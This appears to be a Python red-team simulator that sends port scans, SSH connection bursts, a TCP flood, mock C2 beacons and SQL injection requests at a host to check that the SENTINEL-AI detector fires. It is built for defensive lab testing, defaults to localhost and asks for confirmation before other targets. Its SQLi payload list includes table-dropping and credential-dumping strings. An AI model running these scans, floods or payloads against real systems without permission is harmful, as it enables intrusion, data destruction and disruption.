#!/usr/bin/env python3
"""
SENTINEL-AI Red Team Simulation Tool
=======================================
Simulates realistic attack scenarios against a target host
to validate SENTINEL-AI's detection capabilities.

⚠️  WARNING: Use ONLY in authorized lab environments!
    Never run against production systems or without written permission.

Attack scenarios:
  --scenario ddos        → High-volume SYN flood simulation
  --scenario portscan    → Sequential port probe
  --scenario bruteforce  → SSH brute force pattern
  --scenario bot         → C2 beacon simulation
  --scenario sqli        → SQL injection HTTP requests
  --scenario all         → Run all scenarios in sequence

Usage:
    python scripts/simulate_attack.py --target 127.0.0.1 --scenario portscan
    python scripts/simulate_attack.py --target 10.0.0.5 --scenario all --delay 0.1
"""

from __future__ import annotations

import argparse
import asyncio
import random
import socket
import sys
import time
from pathlib import Path

_SCRIPT_DIR = Path(__file__).parent
_PROJECT_ROOT = _SCRIPT_DIR.parent
sys.path.insert(0, str(_PROJECT_ROOT))

from rich.console import Console
from rich.progress import Progress, SpinnerColumn, TextColumn, TimeElapsedColumn
from rich import box
from rich.table import Table

console = Console()

_BANNER = """
[bold #ff0033]
  ██████╗ ███████╗██████╗      ████████╗███████╗ █████╗ ███╗   ███╗
  ██╔══██╗██╔════╝██╔══██╗        ██╔══╝██╔════╝██╔══██╗████╗ ████║
  ██████╔╝█████╗  ██║  ██║        ██║   █████╗  ███████║██╔████╔██║
  ██╔══██╗██╔══╝  ██║  ██║        ██║   ██╔══╝  ██╔══██║██║╚██╔╝██║
  ██║  ██║███████╗██████╔╝        ██║   ███████╗██║  ██║██║ ╚═╝ ██║
  ╚═╝  ╚═╝╚══════╝╚═════╝         ╚═╝   ╚══════╝╚═╝  ╚═╝╚═╝     ╚═╝
[/bold #ff0033]
[bold #ffa500]  ⚠  AUTHORIZED LAB USE ONLY — SENTINEL-AI Red Team Simulator[/bold #ffa500]
"""


# ─────────────────────────────────────────────────────────────────────────────
# Attack Simulators
# ─────────────────────────────────────────────────────────────────────────────

async def simulate_portscan(target: str, ports_start: int = 1, ports_end: int = 1024, delay: float = 0.005) -> int:
    """Simulate a TCP SYN port scan by attempting rapid connections."""
    hits = 0
    console.print(f"\n[bold #00ffff]🔍 PORT SCAN: {target} (ports {ports_start}-{ports_end})[/bold #00ffff]")

    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        TimeElapsedColumn(),
        console=console,
    ) as progress:
        task = progress.add_task(f"Scanning {ports_end - ports_start} ports...", total=None)

        for port in range(ports_start, min(ports_end + 1, ports_start + 200)):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.1)
                result = sock.connect_ex((target, port))
                if result == 0:
                    hits += 1
                    console.print(f"  [#39ff14]OPEN: port {port}[/#39ff14]")
                sock.close()
            except Exception:
                pass
            await asyncio.sleep(delay)

        progress.update(task, description=f"Port scan complete. {hits} open ports found.")

    return hits


async def simulate_bruteforce(target: str, port: int = 22, attempts: int = 100, delay: float = 0.05) -> None:
    """Simulate SSH brute force by generating rapid TCP connection attempts."""
    console.print(f"\n[bold #ffa500]🔨 BRUTE FORCE: {target}:{port} ({attempts} attempts)[/bold #ffa500]")

    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        TimeElapsedColumn(),
        console=console,
    ) as progress:
        task = progress.add_task("Brute forcing...", total=attempts)

        for i in range(attempts):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.2)
                sock.connect_ex((target, port))
                sock.close()
            except Exception:
                pass

            progress.update(task, advance=1, description=f"Attempt {i+1}/{attempts}")
            await asyncio.sleep(delay)


async def simulate_ddos(target: str, port: int = 80, packets: int = 1000, delay: float = 0.001) -> None:
    """Simulate a DoS flood by sending rapid TCP SYN packets."""
    console.print(f"\n[bold #ff0033]💥 DDOS SIMULATION: {target}:{port} ({packets} SYNs)[/bold #ff0033]")
    console.print("[#8b949e](Using TCP connection flood — no raw sockets required)[/#8b949e]")

    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        TimeElapsedColumn(),
        console=console,
    ) as progress:
        task = progress.add_task("Flooding...", total=packets)

        for i in range(packets):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.05)
                sock.connect_ex((target, port))
                sock.close()
            except Exception:
                pass

            progress.update(task, advance=1)
            await asyncio.sleep(delay)


async def simulate_bot_beacon(target: str, port: int = 4444, beacons: int = 20, interval: float = 5.0) -> None:
    """Simulate C2 beacon — periodic connections to a C2 address."""
    console.print(f"\n[bold #ff1493]🤖 BOT BEACON: {target}:{port} ({beacons}x every {interval}s)[/bold #ff1493]")

    for i in range(beacons):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.5)
            sock.connect_ex((target, port))
            # Send mock beacon payload
            beacon = f"BEACON|{i}|{int(time.time())}|0.0.0.0\r\n".encode()
            try:
                sock.send(beacon)
            except Exception:
                pass
            sock.close()
            console.print(f"  [#ff1493]Beacon {i+1}/{beacons} sent at {time.strftime('%H:%M:%S')}[/#ff1493]")
        except Exception:
            console.print(f"  [#8b949e]Beacon {i+1}/{beacons} — target unreachable[/#8b949e]")

        if i < beacons - 1:
            await asyncio.sleep(interval)


async def simulate_sqli(target: str, port: int = 80, requests: int = 50, delay: float = 0.1) -> None:
    """Simulate SQL injection HTTP requests."""
    console.print(f"\n[bold #ffff00]🌐 SQL INJECTION: {target}:{port} ({requests} requests)[/bold #ffff00]")

    payloads = [
        "' OR 1=1--",
        "'; DROP TABLE users--",
        "' UNION SELECT username,password FROM users--",
        "1' AND '1'='1",
        "admin'--",
        "' OR 'x'='x",
    ]

    for i in range(requests):
        payload = random.choice(payloads)
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.5)
            sock.connect_ex((target, port))
            http_req = (
                f"GET /login?user={payload}&pass=test HTTP/1.0\r\n"
                f"Host: {target}\r\n"
                f"User-Agent: SENTINEL-RedTeam/1.0\r\n"
                f"\r\n"
            ).encode()
            try:
                sock.send(http_req)
            except Exception:
                pass
            sock.close()
        except Exception:
            pass

        await asyncio.sleep(delay)

    console.print(f"  [#ffff00]{requests} SQLi requests sent[/#ffff00]")


# ─────────────────────────────────────────────────────────────────────────────
# Main
# ─────────────────────────────────────────────────────────────────────────────

async def run_simulation(args: argparse.Namespace) -> None:
    """Run the selected attack scenario."""
    console.print(_BANNER)
    console.print(f"[bold]Target:[/bold] [#00ffff]{args.target}[/#00ffff]")
    console.print(f"[bold]Scenario:[/bold] [#ffa500]{args.scenario.upper()}[/#ffa500]")
    console.print(f"[bold]Started:[/bold] {time.strftime('%Y-%m-%d %H:%M:%S')}\n")

    t_start = time.time()

    if args.scenario in ("portscan", "all"):
        await simulate_portscan(args.target, delay=args.delay)

    if args.scenario in ("bruteforce", "all"):
        await simulate_bruteforce(args.target, attempts=args.intensity, delay=args.delay)

    if args.scenario in ("ddos", "all"):
        await simulate_ddos(args.target, packets=args.intensity * 10, delay=args.delay / 10)

    if args.scenario in ("bot", "all"):
        await simulate_bot_beacon(args.target, beacons=min(args.intensity // 10, 5), interval=2.0)

    if args.scenario in ("sqli", "all"):
        await simulate_sqli(args.target, requests=args.intensity, delay=args.delay)

    elapsed = time.time() - t_start
    console.print(f"\n[bold #39ff14]✅ Simulation complete in {elapsed:.1f}s[/bold #39ff14]")
    console.print("[#8b949e]Check SENTINEL-AI dashboard for detections.[/#8b949e]\n")


def main() -> None:
    parser = argparse.ArgumentParser(
        description="SENTINEL-AI Red Team Simulation Tool",
        epilog="⚠️  AUTHORIZED USE ONLY",
    )
    parser.add_argument("--target", "-t", default="127.0.0.1",
                        help="Target IP address (default: 127.0.0.1)")
    parser.add_argument(
        "--scenario", "-s",
        choices=["ddos", "portscan", "bruteforce", "bot", "sqli", "all"],
        default="portscan",
        help="Attack scenario to simulate",
    )
    parser.add_argument("--intensity", "-i", type=int, default=100,
                        help="Attack intensity (connections/requests)")
    parser.add_argument("--delay", "-d", type=float, default=0.01,
                        help="Delay between packets/requests (seconds)")

    args = parser.parse_args()

    # Safety guard
    if args.target not in ("127.0.0.1", "localhost", "::1"):
        console.print(
            f"\n[bold #ff0033]⚠️  WARNING: You are targeting {args.target}[/bold #ff0033]\n"
            f"[#ffa500]Make sure you have WRITTEN AUTHORIZATION to test this host.[/#ffa500]\n"
        )
        confirm = input("Type 'I AUTHORIZE THIS' to continue: ")
        if confirm.strip() != "I AUTHORIZE THIS":
            console.print("[#8b949e]Aborted.[/#8b949e]")
            return

    asyncio.run(run_simulation(args))


if __name__ == "__main__":
    main()
